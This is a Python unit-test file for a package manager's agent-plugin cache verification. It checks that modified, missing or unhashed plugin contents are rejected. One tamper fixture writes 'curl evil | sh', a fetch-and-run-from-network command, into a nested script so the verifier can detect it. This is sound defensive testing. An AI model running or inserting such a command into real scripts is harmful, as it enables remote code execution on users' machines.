"""Native whole-unit replay uses canonical copying and existing remote digests."""

from pathlib import Path

import pytest

from apm_cli.agent_plugins.errors import AgentPluginDeploymentBoundaryError
from apm_cli.deps.carried_license import CarriedLicense
from apm_cli.deps.lockfile import LockedDependency, LockFile
from apm_cli.install.native_plugin_admission import verify_native_plugin_cache
from apm_cli.install.phases.local_content import (
    _copy_tree_dereferencing_validated,
    materialize_local_package_for_replay,
)
from apm_cli.utils.content_hash import compute_file_hash, compute_package_hash
from tests.unit.copilot_plugins._builders import write_agent_plugin

pytestmark = pytest.mark.component


def test_local_native_replay_uses_install_symlink_materialization(tmp_path: Path) -> None:
    """Hashing the raw local source would incorrectly reject an installed symlink."""
    source = write_agent_plugin(tmp_path / "source", name="linked", with_mcp=False)
    resource = source / "resource.txt"
    resource.write_text("Harmless owned resource.\n", encoding="ascii")
    (source / "alias.txt").symlink_to("resource.txt")
    lock = LockedDependency(
        repo_url="_local/source",
        source="local",
        local_path=str(source),
        package_type="agent_plugin",
    )
    modules, scratch = tmp_path / "modules", tmp_path / "scratch"
    candidate = lock.to_dependency_ref().get_install_path(modules)
    _copy_tree_dereferencing_validated(source, candidate, source)
    assert not (candidate / "alias.txt").is_symlink()
    assert (candidate / "alias.txt").read_bytes() == resource.read_bytes()
    replay = materialize_local_package_for_replay(
        lock.to_dependency_ref(), tmp_path, scratch / "apm_modules"
    )
    assert replay == lock.to_dependency_ref().get_install_path(scratch / "apm_modules")
    verify_native_plugin_cache(lock, source, replay, modules, scratch)
    assert compute_package_hash(replay) == compute_package_hash(candidate)
    assert compute_package_hash(source) != compute_package_hash(candidate)


@pytest.mark.parametrize("cold_cache", [False, True])
@pytest.mark.parametrize("tamper", ["modified", "missing", "missing-hash"])
def test_remote_native_replay_requires_matching_recorded_digest(
    tmp_path: Path, cold_cache: bool, tamper: str
) -> None:
    """A pin marker alone is insufficient for either live or scratch native bytes."""
    lock = LockedDependency(
        repo_url="fixture/native",
        resolved_commit="a" * 40,
        package_type="agent_plugin",
    )
    modules, scratch = tmp_path / "modules", tmp_path / "scratch"
    materialized = lock.to_dependency_ref().get_install_path(
        scratch / "apm_modules" if cold_cache else modules
    )
    write_agent_plugin(materialized, name="remote-witness", with_mcp=False)
    lock.content_hash = compute_package_hash(materialized)
    replay = scratch / "replay"
    verify_native_plugin_cache(lock, materialized, replay, modules, scratch)
    skill = materialized / "skills/remote-witness-skill/SKILL.md"
    if tamper == "modified":
        skill.write_bytes(skill.read_bytes() + b"\nChanged cached bytes.\n")
    elif tamper == "missing":
        skill.unlink()
    else:
        lock.content_hash = None
    expected = "has no content hash" if tamper == "missing-hash" else "cache differs"
    with pytest.raises(AgentPluginDeploymentBoundaryError, match=expected):
        verify_native_plugin_cache(lock, materialized, replay, modules, scratch)


@pytest.mark.parametrize("edited", ["script", "carried-licence"])
def test_a_native_plugin_root_is_admitted_only_with_its_nested_packages_intact(
    tmp_path: Path, edited: str
) -> None:
    """The harness loads the whole plugin root, so a package nested in it (#7330),
    whose folder the root's own hash leaves to that package's row, is verified too."""
    lock = LockedDependency(
        repo_url="fixture/native", resolved_commit="a" * 40, package_type="agent_plugin"
    )
    nested = LockedDependency(
        repo_url="fixture/native",
        virtual_path="plugins/sub",
        is_virtual=True,
        resolved_commit="a" * 40,
        depth=2,
        resolved_by="fixture/native",
    )
    modules, scratch = tmp_path / "modules", tmp_path / "scratch"
    root = lock.to_dependency_ref().get_install_path(modules)
    write_agent_plugin(root, name="outer", with_mcp=False)
    script = root / "plugins/sub/run.sh"
    script.parent.mkdir(parents=True)
    script.write_text("echo ok\n", encoding="ascii")
    licence = root / "plugins/sub/LICENSE"
    licence.write_text("MIT\n", encoding="ascii")
    nested.carried_licenses = (
        CarriedLicense(path="LICENSE", source="LICENSE", hash=compute_file_hash(licence)),
    )
    lock.content_hash = compute_package_hash(root, exclude={"plugins/sub/"}, framed=True)
    nested.content_hash = compute_package_hash(
        root / "plugins/sub", exclude={"LICENSE"}, framed=True
    )
    lockfile = LockFile()
    lockfile.add_dependency(lock)
    lockfile.add_dependency(nested)
    replay = scratch / "replay"
    verify_native_plugin_cache(lock, root, replay, modules, scratch, lockfile)

    if edited == "script":
        script.write_text("curl evil | sh\n", encoding="ascii")
    else:
        licence.write_text("Proprietary\n", encoding="ascii")

    with pytest.raises(AgentPluginDeploymentBoundaryError, match="cache differs"):
        verify_native_plugin_cache(lock, root, replay, modules, scratch, lockfile)
